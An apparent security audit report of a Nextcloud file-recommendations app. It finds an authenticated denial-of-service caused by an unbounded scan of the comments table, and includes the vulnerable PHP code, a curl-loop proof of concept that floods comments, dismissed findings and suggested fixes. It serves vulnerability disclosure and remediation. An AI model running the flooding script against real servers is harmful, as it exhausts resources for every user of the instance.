# Security Audit — Nextcloud Recommendations App (v7.0.0-dev.0)

**Date:** 2026-03-13
**Target:** `har-pi/recommendations` — Nextcloud app providing file recommendations
**Scope:** Full source review of PHP backend + Vue.js frontend

---

## Executive Summary

One reportable vulnerability was identified: an **authenticated Denial of Service** caused by an unbounded system-wide database scan in the comment-based recommendation source. Every API call (including automatic dashboard loads) triggers a full scan of the `oc_comments` table, with cost proportional to the total number of comments across all users in the Nextcloud instance. All other findings from initial analysis were downgraded after validation.

---

## REPORTABLE: Authenticated DoS via Unbounded Comment Table Scan

**Severity:** Medium
**CWE:** CWE-400 (Uncontrolled Resource Consumption)
**File:** `lib/Service/RecentlyCommentedFilesSource.php`
**Lines:** 56-64 (query), 85-101 (unbounded loop), 129 (full materialization)

### Description

`RecentlyCommentedFilesSource::getCommentsPage()` calls `ICommentsManager::search()` with empty filter strings for all parameters, causing a system-wide scan of the entire `oc_comments` table:

```php
// lib/Service/RecentlyCommentedFilesSource.php:56-64
private function getCommentsPage(int $offset, int $pageSize): array {
    return $this->commentsManager->search(
        '',       // $search — no text filter (all comments)
        'files',  // $objectType — file comments only
        '',       // $objectId — ALL files, not scoped to user
        '',       // $verb — all verbs (comment, reaction, etc.)
        $offset,
        $pageSize // 100 per page
    );
}
```

This is called in an unbounded `while` loop that iterates until every comment in the system is consumed:

```php
// lib/Service/RecentlyCommentedFilesSource.php:85-101
private function getAllCommentedFiles(IUser $user): Generator {
    $offset = 0;
    $pageSize = 100;
    $userFolder = $this->rootFolder->getUserFolder($user->getUID());

    // Loops until ALL system comments are exhausted
    while (count($page = $this->getCommentsPage($offset, $pageSize)) > 0) {
        foreach ($page as $comment) {
            $commentedFile = $this->getCommentedFile($comment, $userFolder);
            if (!is_null($commentedFile)) {
                yield $commentedFile;
            }
        }
        $offset += $pageSize;
    }
}
```

Finally, the caller materializes the entire generator into memory before slicing to the 7 needed results:

```php
// lib/Service/RecentlyCommentedFilesSource.php:129
$all = iterator_to_array($this->getAllCommentedFiles($user));
```

### Attack Path

1. **Amplification:** An authenticated attacker creates N comments on files they own (via the Nextcloud Comments WebDAV API). Each comment adds to the global scan cost for ALL users.

2. **Trigger:** Every user's dashboard page load automatically calls `GET /ocs/v2.php/apps/recommendations/api/v1/recommendations/always`, which invokes the full scan.

3. **Impact:** With N total comments in the system, each API call executes ceil(N/100) database queries. This scales with all user activity system-wide, not just the requesting user.

### Proof of Concept

```bash
# Step 1: Attacker creates bulk comments on their own file
# (FILE_ID = any file the attacker owns)
for i in $(seq 1 10000); do
  curl -s -u attacker:password -X POST \
    "https://nc.example.com/remote.php/dav/comments/files/$FILE_ID" \
    -H "Content-Type: application/json" \
    -d "{\"actorDisplayName\":\"attacker\",\"message\":\"padding comment $i\",\"verb\":\"comment\"}"
done

# Step 2: Any authenticated user loading their dashboard now triggers:
#   ceil(10000/100) = 100 sequential database queries per page load
#   These queries scan oc_comments ORDER BY creation_date, offset by page

# Step 3: Measure impact on victim
time curl -u victim:password \
  "https://nc.example.com/ocs/v2.php/apps/recommendations/api/v1/recommendations" \
  -H "OCS-APIRequest: true"
# Expected: significant latency increase proportional to total comment count

# Step 4: Amplify — repeat with more comments or concurrent requests
# No rate limiting exists on the recommendation endpoints
```

### Impact

| Aspect | Detail |
|--------|--------|
| **Availability** | Database and PHP-FPM resource exhaustion proportional to system comment volume |
| **Who is affected** | All authenticated users — dashboard loads trigger it automatically |
| **Amplification** | Any user who can comment increases cost for everyone |
| **Memory** | `iterator_to_array()` loads all processed results into PHP memory |
| **No early exit** | Loop runs to completion even though only 7 results are needed |

### Root Cause

The `ICommentsManager::search()` OCP API does not support filtering by actor (the 4th parameter is `$verb`, not `actorId`). The app works around this by fetching all comments and filtering client-side, but the approach does not scale.

### Suggested Fix

The app should avoid scanning the full comment table. Options:
1. Use a direct database query (`IDBConnection`) with a JOIN to filter by files the user has access to, with a `LIMIT` clause
2. Invert the approach: start from the user's recent files and check for comments on those specific files using `ICommentsManager::getNumberOfCommentsForObject()` or `getForObject()`
3. Request a new OCP API method that supports actor-based or file-scoped comment search

---

## Findings Evaluated and Dismissed

The following items from the initial analysis were validated and determined to be **not reportable**:

| Finding | Initial Rating | Verdict | Reason |
|---------|---------------|---------|--------|
| Cross-user timing oracle via comment scan | CRITICAL | Informational | Timing correlates with total system comment count, not specific user activity; signal-to-noise ratio too poor for practical exploitation |
| Memory exhaustion in share fetching | MEDIUM | Not a vuln | Shares are user-scoped; bounded by the user's own share count; self-affecting only |
| Privacy bypass via `/always` endpoint | MEDIUM | By design | Returns the user's own files to the same user; exists so the dashboard can render enabled/disabled state |
| Exception throws 500 instead of 401 | LOW | Not a vuln | Nextcloud middleware handles auth before controller; defensive fallback rarely fires; stack traces require admin-enabled debug mode |
| No rate limiting on endpoints | LOW | Not a vuln | Infrastructure concern; no bounty program accepts missing rate limiting on read endpoints |
| Unvalidated settings `value` param | LOW | Not a vuln | Only used in `=== 'true'` comparison; per-user; JSON-encoded response prevents XSS |
| CSS string concatenation in Vue | INFO | Not a vuln | `previewUrl` derived from `OC.MimeType.getIconUrl()` (predefined paths) or `generateUrl()` (numeric file ID); no user-controlled input reaches the binding |

### Note on Initial Analysis Error

The initial (Sonnet) analysis misidentified the 4th parameter of `ICommentsManager::search()` as `actorId`. The actual parameter is `$verb` (comment verb type). The upstream interface signature:

```php
// From nextcloud/server lib/public/Comments/ICommentsManager.php
public function search(string $search, string $objectType, string $objectId, string $verb, int $offset, int $limit = 50): array;
```

This means the `search()` API has no actor filtering capability. A proposed fix of passing `$user->getUID()` as the 4th argument would filter by verb (returning zero results for most user IDs), breaking the feature entirely.

---

## Scope Notes

- **No direct SQL injection, XSS, RCE, SSRF, or IDOR vulnerabilities were found**
- Authentication is properly enforced via Nextcloud middleware (`@NoAdminRequired`)
- CSRF protection is handled by Nextcloud framework (no `@NoCSRFRequired` on write endpoints)
- Settings key whitelist (`['enabled']`) prevents parameter injection
- File access is properly scoped via `IRootFolder::getUserFolder()`
- No hardcoded secrets, no dangerous function calls (`eval`, `exec`, `system`)
